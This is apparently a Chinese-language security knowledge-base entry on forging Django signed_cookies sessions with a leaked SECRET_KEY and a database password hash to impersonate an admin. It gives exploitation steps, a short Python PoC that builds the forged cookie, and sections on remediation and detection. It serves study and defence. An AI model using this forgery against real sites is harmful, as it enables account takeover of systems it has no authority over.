---
id: web-python-framework-django-signed-cookies-session-forge-auth-user-hash
title: Django signed_cookies 客户端会话伪造：SECRET_KEY 泄露 + 数据库密码哈希计算 _auth_user_hash 冒充 admin
type: scenario
domain: web
path: web/python/framework
technique: django-signed-cookies-session-forge-with-password-hash
tags:
- python
- django
- session
- cookie
- signed-cookies
- secret-key
- auth-bypass
- hmac
- source-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1252
  verified_at: '2026-12-14T14:03:34+08:00'
  notes: 已对照原文核对 settings 泄露、signed_cookies 后端固定 salt、_auth_user_hash=salted_hmac(key_salt, 数据库密码哈希, SECRET_KEY) 的推导与验证代码；原文未明确标注受影响版本区间（环境 Django 2.2），未设置 affected_versions
url: /docs/web/python/framework/web-python-framework-django-signed-cookies-session-forge-auth-user-hash/
draft: false
kb_aliases:
- Django cookie session 伪造
- Django 客户端 session 签名伪造
- _auth_user_hash 计算
- SECRET_KEY 泄露伪造 session
- django.core.signing 会话伪造
---

## 一句话结论

当 Django 使用 `SESSION_ENGINE='django.contrib.sessions.backends.signed_cookies'`（整个 session 存在客户端 cookie 里）且源码 SECRET_KEY 与数据库中的密码哈希同时泄露时，攻击者可用 `django.core.signing.dumps` 以 SECRET_KEY 为 key、`salt='django.contrib.sessions.backends.signed_cookies'` 重新签名任意 session 字典：`_auth_user_id` 改成目标用户，`_auth_user_hash` 用 `salted_hmac("django.contrib.auth.models.AbstractBaseUser.get_session_auth_hash", 目标密码哈希, secret=SECRET_KEY)` 算出，即可伪造 admin 会话登录后台。

## 原理

- **signed_cookies 把 session 放客户端**：`django.contrib.sessions.backends.signed_cookies.SessionStore.load()` 直接对 cookie 值调用 `signing.loads(self.session_key, serializer=..., max_age=..., salt='django.contrib.sessions.backends.signed_cookies')`；`dumps` 用 TimestampSigner 以 SECRET_KEY 签名，服务端只验证签名与时间戳，不查服务端存储。没有 SECRET_KEY 无法篡改；拿到 SECRET_KEY 即可任意构造。
- **认证字段**：登录时 `django.contrib.auth.login()` 写入 `_auth_user_id`（用户主键）、`_auth_user_backend`（认证后端路径）、`_auth_user_hash`。后续请求由认证中间件按 `_auth_user_id` 载入用户，并用 `constant_time_compare` 比对 `_auth_user_hash` 与 `user.get_session_auth_hash()`。
- **_auth_user_hash 的来源**：`AbstractBaseUser.get_session_auth_hash()` 返回 `salted_hmac("django.contrib.auth.models.AbstractBaseUser.get_session_auth_hash", self.password).hexdigest()`；`self.password` 是 `make_password(raw_password)` 落库后的密码哈希（如 pbkdf2_sha256$...），不是明文。因此只改 `_auth_user_id` 会被 hash 校验拒绝；必须知道目标用户的**数据库密码哈希**才能算出正确 `_auth_user_hash`。
- **为什么源码+库泄露就足够**：SECRET_KEY 用于给 cookie 签名（第一重），密码哈希用于计算 auth hash（第二重）；两样同时泄露（代码仓库带 settings、数据库被拖）时两重保护同时失效，纯客户端即可离线伪造，无需任何服务端漏洞。
- **附带配置问题**：`SESSION_COOKIE_HTTPONLY = False` 让页面 JS 能读 document.cookie，扩大 XSS 窃取面，但不是伪造的必要条件；salt 不是默认值，必须按 signed_cookies 后端源码里的固定 salt 使用。

## 触发条件

- Django 项目使用 `django.contrib.sessions.backends.signed_cookies` 作为 SESSION_ENGINE。
- 攻击者获得 SECRET_KEY（源码/配置泄露、SSTI 读 settings、备份泄露等）与目标用户（如 admin）的数据库密码哈希（拖库、备份、注入导出等）。
- 能向目标站点设置 Cookie（浏览器直接改或脚本请求带 Cookie）。
- 未启用签名时间之外的限制（session 有效期由 TimestampSigner 的 max_age 控制，伪造时可生成当前时间戳）。

## 利用步骤

1. 确认 signed_cookies 后端与 SECRET_KEY：读 `settings.py` 的 `SECRET_KEY`、`SESSION_ENGINE`。
2. 用合法会话 cookie 解码验证参数：`signing.loads(cookie, key=SECRET_KEY, salt='django.contrib.sessions.backends.signed_cookies')`，确认字段结构与 `_auth_user_hash`。
3. 从数据库泄露数据中取目标用户密码哈希（`auth_user.password` 字段，如 `pbkdf2_sha256$150000$...`）。
4. 计算目标 auth hash：`salted_hmac("django.contrib.auth.models.AbstractBaseUser.get_session_auth_hash", admin_hash, secret=SECRET_KEY).hexdigest()`。
5. 构造 session 字典 `{'_auth_user_id': '<admin pk>', '_auth_user_backend': 'django.contrib.auth.backends.ModelBackend', '_auth_user_hash': <上一步值>}`，用 `signing.dumps(..., key=SECRET_KEY, salt='django.contrib.sessions.backends.signed_cookies')` 生成新 cookie。
6. 把 cookie 写入浏览器访问后台，认证中间件校验通过，以 admin 身份登录。

## PoC

```python
from django.core import signing
from django.utils.crypto import salted_hmac

SECRET_KEY = '<泄露的 SECRET_KEY>'
admin_hash = '<数据库里 admin 的 password 字段>'   # 不是明文
salt = 'django.contrib.sessions.backends.signed_cookies'
key_salt = 'django.contrib.auth.models.AbstractBaseUser.get_session_auth_hash'

fake = {
    '_auth_user_id': '1',   # 目标用户主键
    '_auth_user_backend': 'django.contrib.auth.backends.ModelBackend',
    '_auth_user_hash': salted_hmac(key_salt, admin_hash, secret=SECRET_KEY).hexdigest(),
}
cookie = signing.dumps(fake, key=SECRET_KEY, salt=salt)
print(cookie)   # 写入 Cookie: sessionid=<cookie>
```

## 变体与关联

- **只有 SECRET_KEY、没有密码哈希**：可伪造匿名 session 或影响依赖 session 数据的逻辑，但 `_auth_user_hash` 校验挡住对已有用户的冒充；若目标系统自定义了认证后端/未使用 `get_session_auth_hash`，则可能仅凭 SECRET_KEY 伪造。
- **SECRET_KEY 的获取途径**：源码/配置泄露、Django DEBUG 页、SSTI 读 settings、备份/仓库泄露；库内 Django SSTI 读 SECRET_KEY 卡可作为上游。
- **同族**：Flask 客户端 session 伪造（弱密钥/泄露密钥后用 flask-unsign 签名）、Bottle 签名 cookie 的 pickle RCE；区别是 Django signed_cookies 用 JSON+签名且额外有 auth hash 校验，不直接反序列化执行代码。
- **修复**：SECRET_KEY 不入库/不进公开仓库，泄露后立即轮换；对高敏系统改用数据库/缓存 session 后端；密码哈希与 SECRET_KEY 分域保管；`SESSION_COOKIE_HTTPONLY=True`。

## 检测与防御

- 检测：仓库/镜像扫描 SECRET_KEY 硬编码；监控同一账号短时间内 cookie 签名值异常变化、异地登录；检查 session cookie 是否可被 JS 读取。
- 防御：SECRET_KEY 用环境变量/密钥管理服务并定期轮换；避免 signed_cookies 存高敏会话；拖库/源码泄露事件后强制全员改密并轮换 SECRET_KEY；开启 HttpOnly/Secure/SameSite。
